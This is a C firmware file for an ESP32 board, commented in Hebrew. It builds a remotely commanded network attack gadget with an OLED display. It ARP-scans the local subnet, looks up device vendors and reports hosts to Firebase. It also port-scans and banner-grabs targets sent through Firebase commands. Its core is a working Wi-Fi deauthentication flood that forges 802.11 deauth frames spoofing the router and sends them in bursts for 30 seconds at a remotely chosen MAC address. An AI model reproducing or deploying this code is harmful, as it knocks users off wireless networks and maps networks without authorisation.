#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_system.h"
#include "esp_wifi.h" // <--- חובה להתקפה!
#include "esp_event.h"
#include "esp_log.h"
#include "nvs_flash.h"
#include "esp_http_client.h"
#include "esp_tls.h"
#include "esp_crt_bundle.h"
#include "cJSON.h"
#include "lwip/etharp.h"
#include "lwip/ip4_addr.h"
#include "lwip/inet.h"
#include "lwip/sockets.h"
#include "tcpip_adapter.h"
#include "driver/gpio.h"
#include "driver/i2c.h"

#include "wifi_connect.h"
#include "firebase_client.h"
#include "public_ip.h"
#include "u8g2.h"
#include "u8g2_esp32_hal.h"

static const char *TAG = "Network_Scanner";

#define MAC_LOOKUP_SERVER_ADDRESS "https://api.macaddress.io/v1/apiKey=put_your_api_key_here&search="
#define MAX_VENDOR_NAME_SIZE 64
#define I2C_MASTER_SCL_IO 22
#define I2C_MASTER_SDA_IO 21
#define I2C_MASTER_NUM    I2C_NUM_0
#define I2C_MASTER_FREQ_HZ 400000

u8g2_t u8g2;
char last_command_ip[16] = {0};
char last_attack_mac[20] = {0}; // למניעת חזרות על אותה התקפה

void i2c_master_init(void) {
    i2c_config_t conf = {
        .mode = I2C_MODE_MASTER,
        .sda_io_num = I2C_MASTER_SDA_IO,
        .scl_io_num = I2C_MASTER_SCL_IO,
        .sda_pullup_en = GPIO_PULLUP_ENABLE,
        .scl_pullup_en = GPIO_PULLUP_ENABLE,
        .master.clk_speed = I2C_MASTER_FREQ_HZ,
    };
    i2c_param_config(I2C_MASTER_NUM, &conf);
    i2c_driver_install(I2C_MASTER_NUM, conf.mode, 0, 0, 0);
}

// --- פונקציית המרת מחרוזת MAC לביטים ---
void parse_mac_string(const char *str, uint8_t *mac) {
    unsigned int temp[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x", 
               &temp[0], &temp[1], &temp[2], &temp[3], &temp[4], &temp[5]) == 6) {
        for (int i = 0; i < 6; i++) mac[i] = (uint8_t)temp[i];
    }
}

// --- התקפת Deauth (פונקציית ה-"Bomb") ---
void perform_deauth_attack(const char *target_mac_str) {
    ESP_LOGW(TAG, "!!! BOMB ATTACK ON: %s !!!", target_mac_str);
    
    u8g2_ClearBuffer(&u8g2);
    u8g2_SetFont(&u8g2, u8g2_font_6x10_tf);
    u8g2_DrawStr(&u8g2, 5, 25, "ATTACKING:");
    u8g2_DrawStr(&u8g2, 5, 45, target_mac_str);
    u8g2_SendBuffer(&u8g2);

    // משיגים את ה-MAC של הראוטר הנוכחי
    wifi_ap_record_t ap_info;
    if (esp_wifi_sta_get_ap_info(&ap_info) != ESP_OK) {
        ESP_LOGE(TAG, "Failed to get AP info for attack");
        return;
    }
    
    uint8_t target_mac[6];
    parse_mac_string(target_mac_str, target_mac);
    
    // בניית חבילת ניתוק (Deauthentication Frame)
    uint8_t packet[26] = {
        0xC0, 0x00, 0x3A, 0x01, // Frame Control + Duration
        target_mac[0], target_mac[1], target_mac[2], target_mac[3], target_mac[4], target_mac[5], // Target (Destination)
        ap_info.bssid[0], ap_info.bssid[1], ap_info.bssid[2], ap_info.bssid[3], ap_info.bssid[4], ap_info.bssid[5], // Source (Router)
        ap_info.bssid[0], ap_info.bssid[1], ap_info.bssid[2], ap_info.bssid[3], ap_info.bssid[4], ap_info.bssid[5], // BSSID
        0x00, 0x00, // Sequence
        0x07, 0x00  // Reason Code (Class 3 received from nonassociated STA)
    };

    // ביצוע ההתקפה למשך 30 שניות
    int duration_sec = 30;
    int packets_per_burst = 32; 
    
    for (int i = 0; i < duration_sec * 5; i++) { // לולאה רצה 5 פעמים בשנייה
        for (int k = 0; k < packets_per_burst; k++) {
            // שליחת החבילה האמיתית לאוויר
            esp_wifi_80211_tx(ESP_IF_WIFI_STA, packet, sizeof(packet), true);
        }
        vTaskDelay(pdMS_TO_TICKS(200)); 
        
        if (i % 5 == 0) ESP_LOGI(TAG, "Bombing... %d sec left", duration_sec - (i/5));
    }

    ESP_LOGI(TAG, "Attack Finished.");
    // מחיקת הפקודה מהפיירבייס כדי לא להיתקע בלופ
    firebase_set_data("commands/attack_target", "NONE");
}

// --- זיהוי יצרן (HTTP) ---
void get_vendor_from_web(char* mac, char* vendor_out){
    char r_url[512];
    sprintf(r_url, "%s%s", MAC_LOOKUP_SERVER_ADDRESS, mac);
    esp_http_client_config_t config = {
        .url = r_url, .timeout_ms = 4000, .crt_bundle_attach = esp_crt_bundle_attach,
    };
    esp_http_client_handle_t client = esp_http_client_init(&config);
    strcpy(vendor_out, "Network Device"); 
    if (client) {
        if (esp_http_client_perform(client) == ESP_OK) {
            int len = esp_http_client_read(client, vendor_out, MAX_VENDOR_NAME_SIZE - 1);
            if (len > 0) vendor_out[len] = '\0';
        }
        esp_http_client_cleanup(client);
    }
}

// --- Nmap Scan ---
void perform_targeted_port_scan(const char *target_ip) {
    ESP_LOGI(TAG, "!!! NMAP SCAN: %s !!!", target_ip);
    cJSON *status = cJSON_CreateObject();
    cJSON_AddStringToObject(status, "ip", target_ip);
    cJSON_AddStringToObject(status, "status", "Scanning...");
    char *s = cJSON_PrintUnformatted(status);
    firebase_set_data("scan_results/last_scan", s);
    free(s); cJSON_Delete(status);

    int ports[] = {21, 22, 80, 443, 445, 3389, 8080};
    int n = sizeof(ports) / sizeof(ports[0]);
    cJSON *results_obj = cJSON_CreateObject();
    cJSON_AddStringToObject(results_obj, "ip", target_ip);
    cJSON_AddStringToObject(results_obj, "status", "Completed");

    for (int i = 0; i < n; i++) {
        struct sockaddr_in dest_addr;
        dest_addr.sin_addr.s_addr = inet_addr(target_ip);
        dest_addr.sin_family = AF_INET;
        dest_addr.sin_port = htons(ports[i]);
        int sock = socket(AF_INET, SOCK_STREAM, IPPROTO_IP);
        if (sock < 0) continue;
        struct timeval tv = { .tv_sec = 0, .tv_usec = 400000 }; 
        setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
        
        int err = connect(sock, (struct sockaddr *)&dest_addr, sizeof(dest_addr));
        char port_key[16]; sprintf(port_key, "p%d", ports[i]);
        if (err == 0) {
            cJSON_AddStringToObject(results_obj, port_key, "OPEN");
            char banner[64] = {0};
            if (ports[i] == 80 || ports[i] == 8080) send(sock, "HEAD / HTTP/1.0\r\n\r\n", 19, 0);
            recv(sock, banner, sizeof(banner)-1, 0);
            if(strlen(banner) > 0) {
                 char info_key[32]; sprintf(info_key, "info_%d", ports[i]);
                 cJSON_AddStringToObject(results_obj, info_key, banner);
            }
        } else {
            cJSON_AddStringToObject(results_obj, port_key, "CLOSED");
        }
        close(sock);
        vTaskDelay(pdMS_TO_TICKS(20));
    }
    char *json_str = cJSON_PrintUnformatted(results_obj);
    firebase_set_data("scan_results/last_scan", json_str); 
    free(json_str); cJSON_Delete(results_obj);
}

// --- בדיקת פקודות (התקפה + סריקה) ---
void check_for_remote_commands() {
    // 1. בדיקת סריקה רגילה
    char *cmd_ip = firebase_get_data("commands/scan_target"); 
    if (cmd_ip != NULL && strlen(cmd_ip) > 6 && strcmp(cmd_ip, "NONE") != 0) {
        if (strcmp(cmd_ip, last_command_ip) != 0) {
            strncpy(last_command_ip, cmd_ip, 15);
            u8g2_ClearBuffer(&u8g2);
            u8g2_SetFont(&u8g2, u8g2_font_6x10_tf);
            u8g2_DrawStr(&u8g2, 5, 25, "Scanning...");
            u8g2_DrawStr(&u8g2, 5, 45, cmd_ip);
            u8g2_SendBuffer(&u8g2);
            perform_targeted_port_scan(cmd_ip);
        }
    }
    if (cmd_ip) free(cmd_ip);

    // 2. בדיקת פקודת התקפה (BOMB)
    char *attack_mac = firebase_get_data("commands/attack_target");
    if (attack_mac != NULL && strlen(attack_mac) > 10 && strcmp(attack_mac, "NONE") != 0) {
        if (strcmp(attack_mac, last_attack_mac) != 0) {
            strncpy(last_attack_mac, attack_mac, 19);
            perform_deauth_attack(attack_mac);
        }
    }
    if (attack_mac) free(attack_mac);
}

// --- סריקת רשת ---
void send_arp_full_scan(char * from_ip) {
    void * netif = NULL; tcpip_adapter_get_netif(0, &netif);
    struct netif *netif_interface = (struct netif *)netif;
    
    // שליחה
    for (int i = 1; i < 255; i++) {
        if (i % 40 == 0) check_for_remote_commands(); 
        char test[32]; sprintf(test, "%s%d", from_ip, i);
        ip_addr_t test_ip; ipaddr_aton(test, &test_ip);
        etharp_request(netif_interface, (ip4_addr_t*)&test_ip);
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    
    // איסוף
    for (int i = 1; i < 255; i++) {
        char test[32]; sprintf(test, "%s%d", from_ip, i);
        ip_addr_t test_ip; ipaddr_aton(test, &test_ip);
        ip4_addr_t *ipaddr_ret = NULL; struct eth_addr *eth_ret = NULL;
        
        if (etharp_find_addr(NULL, (ip4_addr_t*)&test_ip, &eth_ret, (const ip4_addr_t**)&ipaddr_ret) >= 0) {
            char mac[20];
            char final_name[MAX_VENDOR_NAME_SIZE] = {0}; 
            sprintf(mac, "%02X:%02X:%02X:%02X:%02X:%02X",
                    eth_ret->addr[0], eth_ret->addr[1], eth_ret->addr[2],
                    eth_ret->addr[3], eth_ret->addr[4], eth_ret->addr[5]);
            
            firebase_send_device(ipaddr_ntoa(&test_ip), mac, "Checking Vendor...");
            get_vendor_from_web(mac, final_name);
            firebase_send_device(ipaddr_ntoa(&test_ip), mac, final_name);
            vTaskDelay(pdMS_TO_TICKS(50));
        }
    }
}

static void scanner_task(void *pvParameters) {
    char ip_prefix[16];
    tcpip_adapter_ip_info_t ip_info;
    vTaskDelay(pdMS_TO_TICKS(4000));
    if (tcpip_adapter_get_ip_info(0, &ip_info) == ESP_OK) {
        char *ip_str = ip4addr_ntoa(&ip_info.ip);
        char *last_dot = strrchr(ip_str, '.');
        if (last_dot) {
            int len = last_dot - ip_str + 1;
            strncpy(ip_prefix, ip_str, len); ip_prefix[len] = '\0';
        }
    } else { strcpy(ip_prefix, "192.168.1."); }

    while (1) {
        check_for_remote_commands();
        static int count = 0;
        if (count++ > 30) {
             char *pub = (char*)fetch_public_ip();
             if(pub) {
                 firebase_set_router_ip(pub);
                 u8g2_ClearBuffer(&u8g2);
                 u8g2_SetFont(&u8g2, u8g2_font_6x10_tf); 
                 u8g2_DrawStr(&u8g2, 5, 20, "Router IP:");
                 u8g2_DrawStr(&u8g2, 5, 40, pub);
                 u8g2_SendBuffer(&u8g2);
             }
             count = 0;
        }
        send_arp_full_scan(ip_prefix);
        vTaskDelay(pdMS_TO_TICKS(2000));
    }
}

void app_main() {
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ret = nvs_flash_init();
    }
    ESP_ERROR_CHECK(ret);
    i2c_master_init();
    u8g2_esp32_hal_t u8g2_hal = { .sda_pin = I2C_MASTER_SDA_IO, .scl_pin = I2C_MASTER_SCL_IO };
    u8g2_esp32_hal_init(u8g2_hal);
    u8g2_Setup_sh1106_i2c_128x64_noname_f(&u8g2, U8G2_R0, u8g2_esp32_i2c_byte_cb, u8g2_esp32_gpio_and_delay_cb);
    u8g2_InitDisplay(&u8g2);
    u8g2_SetPowerSave(&u8g2, 0); 
    wifi_init_sta();
    xTaskCreate(&scanner_task, "scanner_task", 16384, NULL, 5, NULL);
}